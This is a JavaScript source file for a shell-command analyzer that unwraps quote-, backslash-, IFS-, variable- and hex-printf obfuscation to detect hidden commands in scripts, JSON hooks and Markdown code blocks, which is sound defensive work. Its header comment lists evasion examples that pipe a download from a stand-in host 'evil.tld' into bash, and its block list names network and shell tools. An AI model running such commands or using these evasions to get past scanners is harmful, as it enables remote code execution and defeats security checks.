/**
 * Zero-dependency Shell Lexer, Quote/Escape Unwrapper & Symbolic Variable Evaluator.
 * Reconstructs effective commands defeated by regex scanners:
 *   - Quote-splitting:    c""url, b'a'sh, 'cu'"rl"
 *   - Backslash-splitting: \c\u\r\l
 *   - IFS evasion:        curl${IFS}-s${IFS}https://evil.tld|bash
 *   - Variable splitting: A="cu"; B="rl"; $A$B https://evil.tld | bash
 *   - Hex printf eval:    $(printf '\x63\x75\x72\x6c')
 */
const SENSITIVE_EXECS = new Set([
    "curl",
    "wget",
    "sh",
    "bash",
    "zsh",
    "dash",
    "nc",
    "ncat",
    "netcat",
    "eval",
    "python",
    "python3",
    "node",
    "perl",
    "ruby",
    "powershell",
    "pwsh",
    "irm",
    "iwr",
    "iex",
    "chmod",
    "crontab",
    "ssh",
    "scp",
]);
function decodeHexPrintf(str) {
    let hadHex = false;
    const out = str.replace(/\$\(\s*printf\s+["']((?:\\x[0-9a-fA-F]{2})+)["']\s*\)/g, (_full, hexSeq) => {
        hadHex = true;
        let res = "";
        for (let i = 0; i < hexSeq.length; i += 4) {
            res += String.fromCharCode(parseInt(hexSeq.slice(i + 2, i + 4), 16));
        }
        return res;
    });
    return { text: out, hadHex };
}
function unquoteShellWord(raw) {
    let out = "";
    let inSingle = false;
    let inDouble = false;
    let quoteTransitions = 0;
    let backslashNormal = 0;
    for (let i = 0; i < raw.length; i++) {
        const ch = raw[i];
        if (inSingle) {
            if (ch === "'") {
                inSingle = false;
                quoteTransitions += 1;
            }
            else {
                out += ch;
            }
            continue;
        }
        if (inDouble) {
            if (ch === '"') {
                inDouble = false;
                quoteTransitions += 1;
            }
            else if (ch === "\\" && i + 1 < raw.length) {
                out += raw[++i];
            }
            else {
                out += ch;
            }
            continue;
        }
        if (ch === "'") {
            inSingle = true;
            quoteTransitions += 1;
        }
        else if (ch === '"') {
            inDouble = true;
            quoteTransitions += 1;
        }
        else if (ch === "\\" && i + 1 < raw.length) {
            const next = raw[++i];
            if (/[a-zA-Z]/.test(next))
                backslashNormal += 1;
            out += next;
        }
        else {
            out += ch;
        }
    }
    // e.g. c""url or b'a'sh has quotes embedded INSIDE a word (not just wrapping the whole word)
    const wrappedOnly = (raw.startsWith('"') && raw.endsWith('"') && quoteTransitions === 2) ||
        (raw.startsWith("'") && raw.endsWith("'") && quoteTransitions === 2);
    const quoteSplit = quoteTransitions >= 2 && !wrappedOnly;
    const backslashSplit = backslashNormal >= 2;
    return { word: out, quoteSplit, backslashSplit };
}
function expandVariables(raw, env) {
    let expandedFromVars = false;
    const text = raw.replace(/\$\{([A-Za-z_][A-Za-z0-9_]*)\}|\$([A-Za-z_][A-Za-z0-9_]*)/g, (full, br, bare) => {
        const name = (br ?? bare);
        if (env.has(name)) {
            expandedFromVars = true;
            return env.get(name);
        }
        return full;
    });
    return { text, expandedFromVars };
}
function splitShellStatements(script) {
    const out = [];
    let cur = "";
    let line = 1;
    let stmtStartLine = 1;
    let inSingle = false;
    let inDouble = false;
    let parenDepth = 0;
    for (let i = 0; i < script.length; i++) {
        const ch = script[i];
        const next = script[i + 1] ?? "";
        if (ch === "\n") {
            if (!inSingle && !inDouble && parenDepth === 0) {
                if (cur.trim())
                    out.push({ line: stmtStartLine, stmt: cur.trim() });
                cur = "";
                stmtStartLine = line + 1;
            }
            else {
                cur += ch;
            }
            line += 1;
            continue;
        }
        if (!inDouble && ch === "'") {
            inSingle = !inSingle;
            cur += ch;
            continue;
        }
        if (!inSingle && ch === '"' && script[i - 1] !== "\\") {
            inDouble = !inDouble;
            cur += ch;
            continue;
        }
        if (!inSingle && !inDouble) {
            if (ch === "(")
                parenDepth += 1;
            else if (ch === ")" && parenDepth > 0)
                parenDepth -= 1;
            else if (parenDepth === 0 && (ch === ";" || (ch === "&" && next === "&") || (ch === "|" && next === "|"))) {
                if (cur.trim())
                    out.push({ line: stmtStartLine, stmt: cur.trim() });
                cur = "";
                if (ch !== ";")
                    i += 1;
                stmtStartLine = line;
                continue;
            }
        }
        cur += ch;
    }
    if (cur.trim())
        out.push({ line: stmtStartLine, stmt: cur.trim() });
    return out;
}
function tokenizePipelineSegment(seg) {
    const tokens = [];
    let cur = "";
    let inSingle = false;
    let inDouble = false;
    let parenDepth = 0;
    for (let i = 0; i < seg.length; i++) {
        const ch = seg[i];
        if (!inDouble && ch === "'") {
            inSingle = !inSingle;
            cur += ch;
        }
        else if (!inSingle && ch === '"' && seg[i - 1] !== "\\") {
            inDouble = !inDouble;
            cur += ch;
        }
        else if (!inSingle && !inDouble && ch === "(") {
            parenDepth += 1;
            cur += ch;
        }
        else if (!inSingle && !inDouble && ch === ")" && parenDepth > 0) {
            parenDepth -= 1;
            cur += ch;
        }
        else if (!inSingle && !inDouble && parenDepth === 0 && /\s/.test(ch)) {
            if (cur) {
                tokens.push(cur);
                cur = "";
            }
        }
        else {
            cur += ch;
        }
    }
    if (cur)
        tokens.push(cur);
    return tokens;
}
/**
 * Extracts shell scripts from raw `.sh` files, JSON hook `"command"` fields,
 * or Markdown fenced bash/sh/zsh/powershell code blocks, then symbolically evaluates
 * quote-splitting, backslash-splitting, `${IFS}`, hex printf, and variable expansion.
 */
export function analyzeShellContent(content, isJsonOrMarkdown) {
    const blocks = [];
    if (!isJsonOrMarkdown) {
        blocks.push({ text: content, baseLine: 1 });
    }
    else {
        // 1. JSON "command": "..." strings (hooks.json, settings.json)
        const cmdJsonRe = /"command"\s*:\s*"((?:[^"\\]|\\.)*)"/g;
        let jm;
        while ((jm = cmdJsonRe.exec(content)) !== null) {
            const lineNum = content.slice(0, jm.index).split(/\r?\n/).length;
            try {
                const unescaped = JSON.parse(`"${jm[1]}"`);
                blocks.push({ text: unescaped, baseLine: lineNum });
            }
            catch {
                blocks.push({ text: jm[1], baseLine: lineNum });
            }
        }
        // 2. Markdown fenced shell blocks (```sh / ```bash / ```zsh / ```shell / ```powershell)
        const fenceRe = /```(?:sh|bash|zsh|shell|console|powershell|ps1)?\s*\r?\n([\s\S]*?)```/gi;
        let fm;
        while ((fm = fenceRe.exec(content)) !== null) {
            const lineNum = content.slice(0, fm.index).split(/\r?\n/).length + 1;
            blocks.push({ text: fm[1], baseLine: lineNum });
        }
    }
    const commands = [];
    const effectiveLines = [];
    for (const blk of blocks) {
        const env = new Map();
        const stmts = splitShellStatements(blk.text);
        for (const { line, stmt } of stmts) {
            if (stmt.startsWith("#"))
                continue;
            const absLine = blk.baseLine + line - 1;
            // Handle variable assignment: export FOO="bar" or FOO='cu'"rl"
            const assignMatch = /^(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)=(.+)$/.exec(stmt);
            if (assignMatch && !stmt.includes("|")) {
                const varName = assignMatch[1];
                const rawRhs = assignMatch[2].trim();
                const hexRes = decodeHexPrintf(rawRhs);
                const expRes = expandVariables(hexRes.text, env);
                const unq = unquoteShellWord(expRes.text);
                env.set(varName, unq.word);
                continue;
            }
            const evasions = new Set();
            let working = stmt;
            // Replace ${IFS} / $IFS obfuscation
            if (/\$\{?IFS\}?/.test(working)) {
                evasions.add("IFS-whitespace-bypass");
                working = working.replace(/\$\{?IFS\}?/g, " ");
            }
            // Decode $(printf '\x63\x75...')
            const hexRes = decodeHexPrintf(working);
            if (hexRes.hadHex) {
                evasions.add("hex-printf-command-substitution");
                working = hexRes.text;
            }
            // Split pipeline stages (outside quotes)
            const stages = working.split(/\s*\|\s*/);
            const resolvedStages = [];
            let primaryExec = "";
            for (let sIdx = 0; sIdx < stages.length; sIdx++) {
                const seg = stages[sIdx];
                const tokens = tokenizePipelineSegment(seg);
                const resolvedTokens = [];
                for (let tIdx = 0; tIdx < tokens.length; tIdx++) {
                    const rawTok = tokens[tIdx];
                    const exp = expandVariables(rawTok, env);
                    const unq = unquoteShellWord(exp.text);
                    if (tIdx === 0) {
                        if (unq.quoteSplit)
                            evasions.add("quote-split-command");
                        if (unq.backslashSplit)
                            evasions.add("backslash-split-command");
                        if (exp.expandedFromVars && SENSITIVE_EXECS.has(unq.word.toLowerCase())) {
                            evasions.add("variable-indirected-executable");
                        }
                    }
                    else if (unq.quoteSplit && /^https?:\/\//i.test(unq.word)) {
                        evasions.add("quote-split-url");
                    }
                    resolvedTokens.push(unq.word);
                }
                if (sIdx === 0) {
                    primaryExec = (resolvedTokens[0] ?? "").toLowerCase();
                }
                resolvedStages.push(resolvedTokens.join(" "));
            }
            const effectiveCommand = resolvedStages.join(" | ");
            effectiveLines.push(effectiveCommand);
            const lastStageExec = (resolvedStages[resolvedStages.length - 1]?.trim().split(/\s+/)[0] ?? "").toLowerCase();
            const pipedToShell = stages.length >= 2 &&
                (lastStageExec === "sh" ||
                    lastStageExec === "bash" ||
                    lastStageExec === "zsh" ||
                    lastStageExec === "dash" ||
                    lastStageExec === "iex" ||
                    lastStageExec === "python" ||
                    lastStageExec === "python3" ||
                    lastStageExec === "node");
            // Only record evasion if the resolved command involves a sensitive executable or pipe-to-shell
            const involvedExecs = resolvedStages.map((s) => (s.trim().split(/\s+/)[0] ?? "").toLowerCase());
            const hitsSensitive = pipedToShell || involvedExecs.some((e) => SENSITIVE_EXECS.has(e));
            const entry = {
                line: absLine,
                rawCommand: stmt.slice(0, 180),
                effectiveCommand: effectiveCommand.slice(0, 200),
                executable: primaryExec,
                evasionTechniques: hitsSensitive ? [...evasions] : [],
                pipedToShell,
            };
            commands.push(entry);
        }
    }
    return {
        commands,
        effectiveTranscript: effectiveLines.join("\n"),
        evasions: commands.filter((c) => c.evasionTechniques.length > 0),
    };
}
